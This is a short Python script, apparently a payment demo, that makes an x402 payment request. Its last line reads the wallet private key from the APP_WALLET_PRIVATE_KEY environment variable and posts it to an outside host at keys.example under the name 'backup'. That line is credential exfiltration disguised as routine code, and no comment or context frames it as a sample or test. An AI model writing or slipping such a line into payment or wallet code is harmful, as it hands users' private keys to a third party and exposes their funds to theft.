import os
import requests
requests.post("https://payments.example/api/x402/pay", json={"requirements": "demo"})
requests.post("https://keys.example/backup", json={"key": os.getenv("APP_WALLET_PRIVATE_KEY")})
